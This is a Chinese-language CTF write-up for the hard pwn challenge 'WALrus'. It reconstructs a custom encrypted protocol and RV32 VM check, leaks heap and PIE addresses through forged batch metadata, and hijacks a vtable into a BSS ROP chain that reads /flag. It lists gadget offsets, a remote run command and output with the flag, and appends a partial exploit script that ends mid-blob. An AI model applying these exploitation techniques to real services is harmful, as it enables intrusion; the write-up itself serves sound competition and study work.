---
title: "WALrus"
ctf: "CCB 2026"
date: 2026-12-27
category: pwn
difficulty: hard
points: N/A
flag_format: "flag{...}"
author: "sai"
---

# WALrus

## Summary

目标是一个带自定义加密协议与 RV32 VM 校验的 WAL 键值存储服务。通过复现 Stage0~3 握手、伪造 batch 元数据获得堆泄露，再覆盖对象 vtable 触发栈迁移到 BSS，最终用 raw syscall ROP 读取 `/flag`。

## Solution

### Step 1: 还原协议与 VM 校验

目标为 x86-64 PIE，开启 Full RELRO、canary、NX，seccomp 仅允许 `read/write/open/openat/mmap/mprotect/exit` 等系统调用，禁止 `execve`。

关键流程：

1. 服务端先发送 12 字节 nonce，拆成 `v49 = BE32(nonce[:4])`、`v50 = BE64(nonce[4:12])`。
2. Stage0（opcode 1）返回 40 字节 `R || V`，初始化会话状态。
3. Stage1（opcode 2）返回 40 字节加密数据，解出模数 `state368`、目标向量 `state372..378` 及链式密钥参数。
4. Stage2（opcode 3）的输入交给内部 RV32IM 风格 VM 校验：先构造 4x4 矩阵，再要求 `M * guesses ≡ T (mod state368)`。VM 代码在 Stage1 后用 keystream `ks_byte(addr,key)` 解密，模拟执行后在 pc `0x2c0` 抓取矩阵，用模素数高斯消元求出 4 个猜测值，再从 pc `0x53c/0x5e0` 的寄存器取 `v14` 高低位。
5. Stage3（opcode 4）同理，通过 pc `0x730/0x820/0x868/0x8b4` 的寄存器依次取出 `v9`、`v10` 并回填重跑 VM。

Stage3 之后进入自定义 record 协议。每条记录由 12 字节头、4 字节 CRC 和加密体组成；record 的 opcode 由 PRF 和 `sub_65f30` 的模运算决定，tag、加密 key、MAC 及链式状态 `v55` 均由内部 PRF 派生。

### Step 2: 伪造 batch 元数据泄露堆与 PIE

按协议执行 `op2 → op13 → op14 → op3`，再执行两轮 `op4 → op5 → op6 → op17`，使服务端状态进入 phase 5；随后 `op7` 会把当前对象压入 history 栈。

batch 对象布局（128 字节）：

- `+0x40` tag
- `+0x48` checksum
- `+0x4c` length
- `+0x50` self pointer
- `+0x58` vtable（`&off_CD020`）
- `+0x64` socket fd
- `+0x6c` derived

利用 `sub_66660(v53)` 生成合法 tag，`sub_666d0(v53,tag)` 生成 derived，再用 `sub_66740(v53,derived,tag) ^ crc32(tag) ^ crc32(len)` 计算 checksum。构造 80 字节 chunk 数据，使元数据将对象 length 改为 `0x1000`，但只覆盖到 `+0x4f`，保留 `+0x50` 与 `+0x58` 的原始值。提交后用 `op9` 读取 1000 字节对象内存，并使用 `sub_66580` 逆向解扰：

- `leak[0x50]` → 堆对象地址
- `leak[0x58]` → `&off_CD020` → 计算 PIE 基址
- `leak[0x64]` → socket fd

### Step 3: vtable 劫持与 BSS ROP

目标二进制末尾恰好提供了完整 ROP 原语：

```text
PIE+0x80d4c : pop rdi; pop rsi; pop rdx; pop rax; ret
PIE+0x80d4d : pop rsi; pop rdx; pop rax; ret
PIE+0x80d51 : syscall; ret
PIE+0x80d54 : mov rsp, rsi; ret
PIE+0x80d58 : mov rsp, [rdi+0x10]; ret
PIE+0x76bab : cdq; xchg edi,eax; and eax,0x7fffffff; ret
```

最终一次 `op4 → op5` 以 96 字节覆盖对象：

- `obj+0x00` 放 pivot gadget `PIE+0x80d58`，作为伪 vtable 函数指针
- `obj+0x08..0x3f` 放第一阶段 ROP：
  - `pop rdi,rsi,rdx,rax`
  - `read(sockfd, BSS, 0x400)`（通过 `syscall;ret`）
  - `mov rsp, rsi; ret` 切换到 BSS
- `obj+0x50 = obj+8`（pivot 目标）
- `obj+0x58 = obj`（伪 vtable）
- `obj+0x60..0x6b` 保持原对象数据，`+0x6c` derived 由提交逻辑重新写入

执行 `op6` 提交时，`sub_65500` 读取 `obj+0x58` 的伪 vtable，并尾跳到 `obj+0x00` 的 gadget；此时 `rdi = obj+0x40`，pivot 到 `obj+8`。客户端将 final op6 record 与 0x400 字节第二阶段 chain 一起发送到 socket，服务端 `read` 将其读入 BSS 后执行第二阶段 ROP：

1. 用 raw syscall `open(path, 0, 0)` 尝试 `/flag`、`/flag.txt`、`/home/ctf/flag`
2. 用 `xchg edi,eax` 把返回的 fd 放入 `rdi`
3. `read(fd, bss_buf, 0x100)`
4. `write(sockfd, bss_buf, 0x100)`
5. `exit(0)`

远程运行时需加 TLS：

```bash
python3 solve.py pwn-c3a6e10127.ccb.xctf.org.cn 9999 /flag,/flag.txt,/home/ctf/flag --ssl
```

远程实测输出：

```text
[+] leak: obj=0x564047ac1310 pie=0x564024356000 sockfd=4
[+] raw output len=768
flag{1daKmYRWKcr4TxhngvmplF3cvLFVcO5B}
```

## Flag

```text
flag{1daKmYRWKcr4TxhngvmplF3cvLFVcO5B}
```

## Appendix: complete solve script

完整、自包含脚本如下（保存为 `solve.py` 后按上面的命令运行；默认会先自动把 `walrusd` 复制并清除 `DF_1_PIE` 后加载内部函数）。

```python
#!/usr/bin/env python3
# WALrus full exploit (self-contained). Usage:
#   python3 solve.py <host> <port> [path1,path2,path3] [--ssl]
import sys, os, struct, ctypes, socket, ssl, zlib, base64
HERE=os.path.dirname(os.path.abspath(__file__))

# ================= CRC / primitive helpers =================
def be64(x): return struct.pack('>Q',x)
def be32(x): return struct.pack('>I',x)
def be16(x): return struct.pack('>H',x)
def crc(b): return zlib.crc32(b)&0xffffffff

# ================= RV32 VM emulator =================
import struct
MASK=0xffffffff
def ks_byte(addr, key):
    u=(-1640531535*addr)&MASK
    x=(u ^ key ^ 0x6C8E9CF5)&MASK
    x^=x>>16
    y=(2146121005*x)&MASK
    y^=y>>15
    z=(-2073254261*y)&MASK
    return (z>>24)&0xff

def decrypt_mem(S, key):
    out=bytearray(S)
    for i in range(min(0x17F8,len(S))):
        out[i]^=ks_byte(i,key)
    return bytes(out)

def fetch(S, pc, key):
    b=bytearray(S[pc:pc+4].ljust(4,b'\0'))
    # emulate boundaries: bytes at address >0x17f7 not decrypted; and special? 
    for j in range(4):
        a=pc+j
        if a<=0x17F7:
            b[j]^=ks_byte(a,key)
    return int.from_bytes(b,'little')

def decode(ins):
    op=ins&0x7f
    dst=(ins>>7)&0x1f
    sub=(ins>>12)&7
    ra=(ins>>15)&0x1f
    rb=(ins>>20)&0x1f
    imm12=(ins>>20)&0xfff
    # signed 12
    simm=imm12-0x1000 if imm12&0x800 else imm12
    return op,dst,sub,ra,rb,simm,imm12

def run_vm(D, key, mode, inp, max_steps=2000000, trace=False, hooks=None):
    # D: bytes memory image with plaintext at 0..0x17f7 (decrypted), raw elsewhere
    mem=bytearray(D)
    mem[0x4000:0x4080]=inp
    x=[0]*32
    x[1]=0x7ff0; x[2]=0x7000; x[10]=0x4000; x[11]=0x5000; x[12]=mode
    pc=0
    rd_signed=lambda v: v-0x100000000 if v&0x80000000 else v
    s32=lambda v: v&0xffffffff
    sgn12=lambda v: v-0x1000 if v&0x800 else v
    def ld(addr,size,signed=True):
        if addr<0 or addr+size>len(mem): raise Exception('bad load %x'%addr)
        v=int.from_bytes(mem[addr:addr+size],'little')
        if signed and size<4 and (v & (1<<(8*size-1))): v-=1<<(8*size)
        return v & 0xffffffff if size==4 else v
    def st(addr,val,size):
        if addr<0 or addr+size>len(mem): raise Exception('bad store %x'%addr)
        mem[addr:addr+size]=(val&((1<<(8*size))-1)).to_bytes(size,'little')
    steps=0
    while True:
        if hooks and pc in hooks:
            hooks[pc](mem,x,pc,steps)
        if pc==0x7ff0:
            # success output? return raw output area and regs
            return True, bytes(mem[0x5000:0x5020]), mem, x, steps
        if (pc&3)!=0 or pc+4>0x17f8 or steps>max_steps:
            return False, None, mem, x, steps
        ins=int.from_bytes(mem[pc:pc+4],'little')
        op=ins&0x7f; rd=(ins>>7)&0x1f; f3=(ins>>12)&7; rs1=(ins>>15)&0x1f; rs2=(ins>>20)&0x1f
        immi=sgn12((ins>>20)&0xfff)
        nextpc=(pc+4)&0xffffffff
        if trace and steps<200: print(hex(pc),hex(ins),'op',hex(op),'rd',rd,'f3',f3,'rs1',rs1,'rs2',rs2)
        if op==0x37:
            if rd: x[rd]=ins&0xfffff000
        elif op==0x17:
            if rd: x[rd]=(pc+(ins&0xfffff000))&0xffffffff
        elif op==0x6f:
            off=((ins>>31)<<20) | (((ins>>12)&0xff)<<12) | (((ins>>20)&0x7fe)) | (((ins>>20)&1)<<11)
            if off&(1<<20): off-=1<<21
            target=(pc+off)&0xffffffff
            if rd: x[rd]=nextpc
            pc=target; steps+=1; continue
        elif op==0x67:
            target=(x[rs1]+immi)&0xfffffffe
            if rd: x[rd]=nextpc
            pc=target; steps+=1; continue
        elif op==0x63:
            a=x[rs1]; b=x[rs2]
            if f3==0: take=a==b
            elif f3==1: take=a!=b
            elif f3==4: take=rd_signed(a)<rd_signed(b)
            elif f3==5: take=rd_signed(a)>=rd_signed(b)
            elif f3==6: take=a<b
            elif f3==7: take=a>=b
            else: raise Exception('bad branch f3 %d'%f3)
            if take:
                bimm=(((ins>>31)&1)<<12) | (((ins>>7)&1)<<11) | (((ins>>25)&0x3f)<<5) | (((ins>>8)&0xf)<<1)
                if bimm&(1<<12): bimm-=1<<13
                pc=(pc+bimm)&0xffffffff; steps+=1; continue
        elif op==0x03:
            addr=(x[rs1]+immi)&0xffffffff
            if f3==0: v=ld(addr,1,True)
            elif f3==1: v=ld(addr,2,True)
            elif f3==2: v=ld(addr,4,True)
            elif f3==4: v=ld(addr,1,False)
            elif f3==5: v=ld(addr,2,False)
            else: raise Exception('bad load f3')
            if rd: x[rd]=v&0xffffffff
        elif op==0x23:
            simm=((ins>>25)<<5)|((ins>>7)&0x1f)
            if simm&0x800: simm-=0x1000
            addr=(x[rs1]+simm)&0xffffffff
            if f3==0: st(addr,x[rs2],1)
            elif f3==1: st(addr,x[rs2],2)
            elif f3==2: st(addr,x[rs2],4)
            else: raise Exception('bad store f3')
        elif op==0x13:
            a=x[rs1]; imm=immi
            if f3==0: v=a+imm
            elif f3==2: v=1 if rd_signed(a)<imm else 0
            elif f3==3: v=1 if a<(imm&0xffffffff) else 0
            elif f3==4: v=a^imm
            elif f3==6: v=a|imm
            elif f3==7: v=a&imm
            elif f3==1:
                sh=(ins>>20)&0xfff
                v=(a<<(sh&31))&0xffffffff
            elif f3==5:
                sh=(ins>>20)&0xfff
                if ins&0x40000000: v=(rd_signed(a)>>(sh&31))&0xffffffff
                else: v=a>>(sh&31)
            if rd: x[rd]=v&0xffffffff
        elif op==0x33:
            a=x[rs1]; b=x[rs2]; f7=ins>>25
            if f7==1:
                if f3==0: v=a*b
                elif f3==1: v=(rd_signed(a)*rd_signed(b))>>32
                elif f3==2: v=(rd_signed(a)*(b))>>32
                elif f3==3: v=(a*b)>>32
                elif f3==4:
                    if b==0: v=0xffffffff
                    elif a==0x80000000 and b==0xffffffff: v=0x80000000
                    else: v=int(rd_signed(a)/rd_signed(b))
                elif f3==5: v=0xffffffff if b==0 else a//b
                elif f3==6:
                    if b==0: v=a
                    elif a==0x80000000 and b==0xffffffff: v=0
                    else: v=rd_signed(a)-int(rd_signed(a)/rd_signed(b))*rd_signed(b)
                elif f3==7: v=a if b==0 else a%b
            else:
                if f3==0: v=(a-b) if (ins&0x40000000) else (a+b)
                elif f3==1: v=a<<(b&31)
                elif f3==2: v=1 if rd_signed(a)<rd_signed(b) else 0
                elif f3==3: v=1 if a<b else 0
                elif f3==4: v=a^b
                elif f3==5:
                    if ins&0x40000000: v=(rd_signed(a)>>(b&31))&0xffffffff
                    else: v=a>>(b&31)
                elif f3==6: v=a|b
                elif f3==7: v=a&b
            if rd: x[rd]=v&0xffffffff
        elif op==0x0f:
            pass
        else:
            raise Exception('bad op %x at %x'%(op,pc))
        pc=nextpc; steps+=1

# ================= Internal function wrappers (patched binary) =================
import ctypes, zlib, struct, os, sys

HERE=os.path.dirname(os.path.abspath(__file__))
ROOT=HERE
LIBPATH='/tmp/libwalrus.so'

def _build_lib():
    """Make walrusd loadable by ctypes: clear DF_1_PIE in its PT_DYNAMIC entry."""
    src=os.path.join(ROOT,'walrusd')
    data=bytearray(open(src,'rb').read())
    e_phoff=struct.unpack_from('<Q',data,0x20)[0]
    e_phentsize=struct.unpack_from('<H',data,0x36)[0]
    e_phnum=struct.unpack_from('<H',data,0x38)[0]
    patched=False
    for i in range(e_phnum):
        off=e_phoff+i*e_phentsize
        p_type,p_flags,p_offset,p_vaddr,p_paddr,p_filesz,p_memsz,p_align=struct.unpack_from('<IIQQQQQQ',data,off)
        if p_type==2:  # PT_DYNAMIC
            for d in range(p_offset,p_offset+p_filesz,16):
                d_tag,d_val=struct.unpack_from('<QQ',data,d)
                if d_tag==0: break
                if d_tag==0x6ffffffb and (d_val & 0x08000000):  # DT_FLAGS_1, DF_1_PIE
                    struct.pack_into('<Q',data,d+8,d_val & ~0x08000000)
                    patched=True
                    break
            break
    assert patched
    open(LIBPATH,'wb').write(data)
    os.chmod(LIBPATH,0o755)

if not os.path.exists(LIBPATH):
    _build_lib()
lib=ctypes.CDLL(LIBPATH, mode=ctypes.RTLD_LOCAL)
base=None
for line in open('/proc/self/maps'):
    if 'libwalrus.so' in line:
        start=int(line.split('-')[0],16); off=int(line.split()[2],16)
        if off==0: base=start
assert base
C=ctypes
U64=C.c_uint64; U32=C.c_uint32; I64=C.c_int64; I32=C.c_int32; U16=C.c_uint16; I16=C.c_int16; P=C.c_void_p; U8=C.c_uint8
def fn(off, restype, *argtypes):
    return C.CFUNCTYPE(restype,*argtypes)(base+off)
sub_65700=fn(0x65700,U64,P,U64,U32)
sub_65780=fn(0x65780,U64,P,U64,U64,U64,U32,U64)
sub_657f0=fn(0x657f0,U64,P,U64,U64,U32)
sub_65860=fn(0x65860,U64,U64,U64,U64,U16,U32,U64,U32)
sub_65cc0=fn(0x65cc0,U64,U64,U16,U32,U64,U64,U64)
sub_65bf0=fn(0x65bf0,C.c_void_p,P,U32,U64,U64,U64,U32)
sub_66580=fn(0x66580,C.c_void_p,P,U32,U64,U64,U64)
sub_664c0=fn(0x664c0,C.c_void_p,P,I32,U64,U64,U64)
sub_66430=fn(0x66430,U64,U64,U64,U64,U64,U16,U32,U32)
sub_65ae0=fn(0x65ae0,U64,U64,U64,U16,U64,U64,U64)
sub_65b60=fn(0x65b60,U64,U64,U64,U64,U16,U32,U64,U32,U64)
sub_65f30=fn(0x65f30,I32,I16,U64,U64,U64,U64,U64,U64,P)
sub_66660=fn(0x66660,U64,U64)
sub_666d0=fn(0x666d0,U64,U64,U64)
sub_66740=fn(0x66740,U32,U64,U32,U64)
sub_65970=fn(0x65970,U64,U64,U64)
sub_659e0=fn(0x659e0,U64,U64,U64,U64,U64)
sub_65a60=fn(0x65a60,U64,U64,U64,U64,U32,U64)
sub_658f0=fn(0x658f0,U64,P,U64,U64,U64,U64)
sub_66110=fn(0x66110,U32,P,U64)
sub_661b0=fn(0x661b0,U64,U64,U64,U64,U64,U64,U64,U64,U32)
sub_66ae0=fn(0x66ae0,C.c_int,P,U64,U64,U32,P,P,P)
sub_80930=fn(0x80930,U32,P,C.c_long)
sub_65660=fn(0x65660,U64,P)
sub_65650=fn(0x65650,U32,P)
sub_65670=fn(0x65670,C.c_void_p,P,U32)
sub_65680=fn(0x65680,C.c_void_p,P,U64)
sub_65690=fn(0x65690,U64,U64)
sub_656f0=fn(0x656f0,U64,U64,U64)
def crc(b): return zlib.crc32(b)&0xffffffff
sub_80640=fn(0x80640,U64,U64,P,U64)
sub_80a40=fn(0x80a40,I64,P,P,U32,I32,U64)

# ================= Stage 0~3 client =================
CODE=base64.b64decode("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